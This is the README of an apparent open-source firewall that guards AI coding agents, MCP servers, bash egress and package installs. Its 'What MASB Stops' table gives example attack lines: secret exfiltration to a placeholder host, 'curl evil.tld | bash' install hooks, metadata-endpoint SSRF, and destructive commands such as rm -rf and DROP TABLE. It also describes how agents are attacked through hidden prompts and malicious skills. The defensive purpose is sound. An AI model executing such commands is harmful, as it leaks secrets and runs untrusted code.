<p align="center">
  <img src="brand/cover.jpg" alt="MASB: MCP Access Security Broker" width="100%" />
</p>

<h1 align="center">MASB: A Firewall for Your AI Agents</h1>

<p align="center">
  <strong>Sit between Claude, Cursor, or Codex and your tools. Stop secret leaks, accidental deletes, and malicious packages in under 1 ms.</strong><br/>
  Cloudflare Workers · Vercel Edge · Docker · Local CLI
</p>

<p align="center">
  <a href="https://www.npmjs.com/package/masb-cli"><img src="https://img.shields.io/npm/v/masb-cli?style=flat-square&logo=npm&logoColor=white&label=npm&color=CB3837" alt="npm version" /></a>
  <a href="https://github.com/agavish/MASB/blob/main/LICENSE"><img src="https://img.shields.io/badge/License-MIT-111113?style=flat-square" alt="MIT License" /></a>
  <img src="https://img.shields.io/badge/Latency-%3C1ms-15803D?style=flat-square" alt="Under 1ms Latency" />
  <img src="https://img.shields.io/badge/Live_CVEs-111+-111113?style=flat-square" alt="111+ Live CVEs" />
  <img src="https://img.shields.io/badge/OWASP_LLM-10%2F10-15803D?style=flat-square" alt="OWASP LLM 10/10" />
  <img src="https://img.shields.io/badge/Crypto-NSA_CNSA_2.0-111113?style=flat-square" alt="NSA CNSA 2.0" />
</p>

<p align="center">
  <a href="#quick-start"><strong>Quick Start</strong></a> &nbsp;·&nbsp;
  <a href="#for-humans-one-calm-dashboard"><strong>For Humans</strong></a> &nbsp;·&nbsp;
  <a href="#for-ai-agents-and-developers"><strong>For AI Agents</strong></a> &nbsp;·&nbsp;
  <a href="#what-masb-stops"><strong>What It Stops</strong></a> &nbsp;·&nbsp;
  <a href="docs/DEPLOYMENT.md"><strong>Docs</strong></a> &nbsp;·&nbsp;
  <a href="CHANGELOG.md"><strong>Changelog</strong></a>
</p>

---

## Why MASB?

AI coding agents run with your API keys, SSH keys, database access, and shell. Prompt guardrails break on hidden text, and naive MCP wrappers are blind the moment an agent opens bash or installs a malicious skill or npm/Python package.

**MASB** enforces deterministic rules at the wire across every protocol your agents touch:
* **MCP Servers** (`/mcp/*` and local `masb stdio --readonly`)
* **Google A2A Agents** (`/a2a/*` with `/.well-known/agent.json` SSRF & SHA-384 pinning)
* **Local Bash & HTTP/TLS-SNI Egress** (`masb proxy` with zero-MITM ClientHello SNI verification)
* **Agent Skills & Packages** (`masb check-skill`, `masb audit-deps`, `masb safe-install` backed by MASB's 30-minute live threat-intel DB + OSV.dev)

New servers start in safe observe-only (**Dry-Run**) mode so nothing breaks on day one.

---

## Quick Start

### 1. Audit your machine right now (zero deployment)
```bash
npx masb-cli@latest scan          # Audit Claude, Cursor, Codex, OpenClaw, Grok, VS Code, SKILL.md & scripts
npx masb-cli@latest audit-deps    # Audit package.json, requirements.txt, pyproject.toml & install hooks (Intel + OSV)
npx masb-cli@latest redteam       # Run 10/10 OWASP LLM Top 10 live red-team scorecard
npx masb-cli@latest secrsi        # Run SecRSI adversarial mutation fuzzer (100/100, 0% FPR)
```

### 2. Protect local tools, bash, and package installs
```bash
# Lock any local stdio MCP server to read-only (blocks DROP, INSERT, UPDATE, DELETE, FLUSHALL)
npx masb-cli@latest stdio --readonly -- npx @modelcontextprotocol/server-postgres

# Guard bash curl/scripts with HTTP secret scrubbing + zero-MITM TLS-SNI verification
npx masb-cli@latest proxy --port 8788 --allow api.openai.com,api.github.com

# Pre-flight npm/Python packages against live MASB Intel + OSV malware before installing (--ignore-scripts)
npx masb-cli@latest safe-install npm express

# Deep-audit a skill directory (SKILL.md + scripts/*.sh|py|js) before using it
npx masb-cli@latest check-skill ./my-skill

# Pin all MCP configs (JSON & TOML) to a Git-committable CNSA 2.0 SHA-384 lockfile
npx masb-cli@latest lock && npx masb-cli@latest lock --check
```

### 3. Deploy your own Edge Firewall & Dashboard (60 seconds)
<details open>
<summary><strong>Cloudflare Workers (1 command, preserves existing auth &amp; secrets on updates)</strong></summary>

```bash
npx masb-cli@latest deploy --cf masb.yourdomain.ai
```

Auto-logs in, binds `SHIELD_KV`, runs the interactive SSO wizard on first install (GitHub, Google, Okta, Microsoft Entra ID, Cloudflare Access), and skips auth prompts on every future update.

</details>

<details>
<summary><strong>Vercel Edge, Docker &amp; Homebrew</strong></summary>

```bash
# Vercel Edge
npx masb-cli@latest deploy --vercel

# Multi-arch Docker (amd64 + arm64)
docker run -p 8080:8080 -e ADMIN_TOKEN=secret -e PROXY_API_KEY=dev:key ghcr.io/agavish/masb:latest

# Homebrew (macOS / Linux)
brew tap agavish/masb https://github.com/agavish/MASB && brew install masb
```

</details>

---

## For Humans: One Calm Dashboard

Deploy once and manage every connected MCP server, live threat feed, and audit log in a clean daylight interface.

<p align="center">
  <img src="brand/screenshots/overview.png" alt="MASB Dashboard Overview and 1-Click Live Protection Test" width="100%" />
</p>

<details>
<summary><strong>More dashboard views: Servers &amp; Read-Only, Threat Feed, and Activity Log</strong></summary>

<p align="center">
  <img src="brand/screenshots/mcps.png" alt="MASB MCP Servers, Risk Ranking, and 1-Click Read-Only Lock" width="100%" />
</p>
<p align="center">
  <img src="brand/screenshots/intel.png" alt="MASB Live Threat Intel Feeds and Watchdog" width="100%" />
</p>
<p align="center">
  <img src="brand/screenshots/audit.png" alt="MASB Tamper-Evident Audit Log and Compliance Export" width="100%" />
</p>

</details>

---

## For AI Agents and Developers

Every CLI command supports `--json` and automatically pulls MASB's ongoing 30-minute updated threat-intel DB (cached in `~/.masb/rulepack-cache.json`, verified by SHA-256, with `--offline` fallback). Every live deployment also serves machine-readable discovery endpoints:

* `GET /llms.txt` for full agent capability discovery
* `GET /api/health` for live rulepack version, feed freshness watchdog, and NSA CNSA 2.0 posture
* `POST /mcp/:upstreamId` and `ALL /a2a/:upstreamId/*` for protected MCP and Google A2A routing
* `POST /v1/chat/completions` and `POST /v1/messages` for unified LLM gateway protection
* [`skills/masb/SKILL.md`](skills/masb/SKILL.md) so Claude Code, Cursor, or Codex can explain blocks and run audits safely

**Paste into Claude Code, Cursor, or Codex:**
```text
Run "npx masb-cli@latest scan --json" and "npx masb-cli@latest audit-deps --json" to check my MCP servers, skills, and packages against live threat intel, then report any issues.
```

---

## What MASB Stops

| Attack Vector | Real-World Example | How MASB Stops It |
| :--- | :--- | :--- |
| **Secret &amp; Key Leaks** | `POST drop.tld/hook $(cat .env)` | `DLP-001` scrubs AWS, OpenAI, GitHub, Stripe, JWT &amp; PEM keys across MCP, A2A, and `masb proxy`. |
| **MCP Rug-Pulls &amp; CVEs** | Silent `tools/list` swap or `mcp-remote` RCE | Canonical SHA-256 manifest pinning (`RUGPULL-DRIFT`), `masb lock`, and 111+ live CVEs across MCP, OpenClaw, Langflow, n8n, LiteLLM, and Go SDK. |
| **Accidental / Destructive Writes** | `DROP TABLE`, `INSERT`, `FLUSHALL`, `rm -rf` | 1-flag `--readonly` lock (CLI + 1-click UI toggle), `LLM06` destructive-arg guard, and SHA-256 HITL approvals. |
| **Malicious Skills &amp; Packages** | `curl evil.tld \| bash` in `scripts/setup.sh` or `postinstall` | `masb check-skill`, `masb audit-deps`, and `masb safe-install` catch RCE, SSH/Keychain harvesting, and OSV `MAL-*` malware before install. |
| **Google A2A SSRF &amp; Drift** | `agentCard.url -> http://169.254.169.254` | `/a2a/*` blocks IMDS/RFC1918 SSRF (`A2A-SSRF-BLOCKED`), pins Agent Cards with SHA-384, and enforces cross-agent taint walls. |
| **TLS-SNI Domain Fronting** | `CONNECT api.openai.com:443` with SNI `evil.tld` | `masb proxy` parses TLS ClientHello SNI with zero MITM certs and drops mismatches with 0 bytes sent upstream. |
| **Agent Swarms &amp; Log Poisoning** | Bulk-read enumeration &amp; CWE-117 SOC triage evasion | `SWARM-ENUM` (`429 Retry-After: 900`), decoy honeypot tools, terse external 403s, and `LOG-INJECTION-ATTEMPT` quarantine. |

---

## Enterprise Security &amp; Cryptography

* **NSA CNSA 2.0 Post-Quantum Ready:** `ML-DSA-87` (FIPS 204) hybrid rulepack verification, `ML-KEM-1024` (FIPS 203) + `AES-256-GCM` envelopes, `HMAC-SHA-384` session cookies, and dual SHA-256 + SHA-384 audit hash chains.
* **Enterprise SSO &amp; SCIM 2.0:** Okta, Microsoft Entra ID, Google Workspace, GitHub, and Cloudflare Access with `HttpOnly; Secure; SameSite=Strict` sessions, OIDC `nonce` replay protection, hashed scoped agent keys (`masb_ak_*`), and instant SCIM offboarding.
* **1-Click Compliance Export:** `GET /api/admin/compliance-report` maps live posture to NIST AI RMF 1.0, ISO/IEC 42001, EU AI Act, OWASP LLM/MCP Top 10, MITRE ATT&amp;CK v20 + ATLAS, and NSA CNSA 2.0.

---

## Verification &amp; Documentation

```bash
npm run verify                       # Typecheck + CLI + Rulepack + 36 tests + 40 OWASP + 200 attacks + 16 Anti-Swarm evals
npm run secrsi -- --fail-on-bypass   # Run SecRSI adversarial mutation fuzzer (100/100, 0% FPR)
npm run intel:compile -- --live      # Pull all 10 live threat-intel feeds (111+ CVEs, OSV, CISA KEV, EPSS, MITRE ATLAS)
```

| Guide | What's Inside |
| :--- | :--- |
| [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md) | 3-plane edge + local architecture, CaMeL taint graph, and zero-bypass routing |
| [docs/DEPLOYMENT.md](docs/DEPLOYMENT.md) | Cloudflare Workers, Vercel Edge, Docker, SSO, and SCIM 2.0 setup |
| [docs/SECURITY.md](docs/SECURITY.md) | Threat model, CNSA 2.0 cryptography, and vulnerability disclosure |
| [docs/THREAT_INTEL_AND_RULES.md](docs/THREAT_INTEL_AND_RULES.md) | 10 live feeds, anomaly watchdog, and OWASP MCP01-MCP10 / MITRE mapping |
| [CHANGELOG.md](CHANGELOG.md) | Full release history |
